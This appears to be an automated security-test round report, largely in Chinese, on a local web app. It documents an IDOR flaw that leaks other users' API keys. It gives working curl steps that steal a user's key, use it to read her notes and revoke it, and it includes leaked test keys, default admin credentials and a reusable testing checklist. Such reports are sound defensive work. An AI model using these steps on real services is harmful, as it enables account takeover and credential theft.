# Round 24 Attack Report

- target: http://localhost:3000
- summary: task 扁平端点与项目详情的鉴权（VULN-039/040）都修好了。新增的 API 密钥子系统里，`GET /api/apikeys/:id` **既无归属校验、又返回完整密钥值** → 任意用户按自增 id 读取**他人的 API 密钥明文**，直接拿去 `Authorization: Bearer ak_...` 认证 = **完全账号接管**（已端到端复现：偷 alice 的 key 读到她的私密笔记）。`DELETE /api/apikeys/:id` 同样无归属校验，可吊销任意用户的密钥（拒绝服务）。这是本项目反复出现的「`GET /:id` 单条读越权」家族，但因为读的对象是**凭据本身**，影响直接升到 critical。
- findings_count: 1

## Regression（Round 23→24）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-039 task 扁平端点越权 | GET/PUT /api/tasks/:id | ✅ fixed | 非成员 GET/PUT task → 403 |
| VULN-040 项目详情越权 | GET /api/projects/:id | ✅ fixed | 非成员 GET project → 403 |

## Findings

### [VULN-041] GET/DELETE /api/apikeys/:id 无归属校验 + 返回完整密钥 → 窃取他人 API 密钥 → 账号接管
- severity: critical
- endpoint: GET /api/apikeys/:id ; DELETE /api/apikeys/:id
- repro:
  ```bash
  # alice 生成一个 key
  curl -s -X POST http://localhost:3000/api/apikeys -H 'Content-Type: application/json' -H "Authorization: Bearer $ALICE" -d '{"name":"ci2"}'
  # mallory 按 id 读到 alice 的完整密钥
  STOLEN=$(curl -s http://localhost:3000/api/apikeys/<alice key id> -H "Authorization: Bearer $MAL" | jq -r .key)   # ak_....
  # 用偷到的 key 直接以 alice 身份访问
  curl -s http://localhost:3000/api/notes -H "Authorization: Bearer $STOLEN"    # 返回 alice 的私密笔记
  # 还能吊销 alice 的 key（DoS）
  curl -s -X DELETE http://localhost:3000/api/apikeys/<alice key id> -H "Authorization: Bearer $MAL"   # 200
  ```
- evidence:
  - mallory `GET /api/apikeys/1` → 200，返回 alice 的 `{"userId":2,"name":"ci","key":"ak_5de144443b2d83ce356f060662ce9d8b",...}`（完整明文密钥）。
  - 用偷到的 `ak_4f0b068a7414ee3515f6090048faac5f` 访问 `GET /api/notes` → 返回 alice 私密笔记（`alice_private_apikey_test`，`userId:2`）= 以 alice 身份操作，**账号接管**。
  - `DELETE /api/apikeys/1`（mallory）→ 200，吊销 alice 的密钥。
  - 附带：`GET /api/apikeys/:id` **每次都返回完整密钥值**（非仅创建时一次性展示），本身也是不良实践。
- impact: 任意登录用户按自增 keyId 窃取任意用户的 API 密钥并以其身份完全操作（读写全部数据、访问其权限内一切端点），或吊销任意用户的密钥造成服务中断。凭据管理端点泄露凭据本身，属最高危。
- attack_prompt: 对「凭据/密钥/令牌管理」子系统（api keys / tokens / webhooks secrets / OAuth client secrets）要用**比普通资源更严的两条尺子**测：①`GET/LIST` 是否**只在创建时一次性返回明文**、之后永远只返回**掩码/前缀**（`ak_****`）——若每次 GET 都吐完整值，泄露面极大；②`GET/DELETE /:id` 是否**严格校验归属**——用 B 的账号读/删 A 的凭据 id，成功即凭据窃取/吊销。凭据类资源的 IDOR 不是「读到别人数据」而是「拿到别人身份」，务必验证：偷到的 key 能否真的当 `Authorization` 用（打一个只有对方能访问的端点确认接管）。判据：非属主能取得可用的凭据值即 critical。
- status: open

## Notes for Builder
- 正例：VULN-039/040 修好，回归通过。
- 问题：`GET /api/apikeys/:id`、`DELETE /api/apikeys/:id` 未校验 `key.userId === req.user.id`；且 GET 返回完整密钥值。建议：①这两个端点加严格归属校验；②密钥仅在 `POST` 创建时返回一次完整值，之后 `GET/LIST` 只返回掩码（如 `ak_5de1…9d8b`）；③服务端存储密钥哈希而非明文。因测试中 alice 的密钥已暴露/吊销，建议其重新签发。
- 说明：PoC 期间窃取并用 alice 的测试密钥读取了她的测试笔记、吊销了其测试密钥；未触碰他人真实数据；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
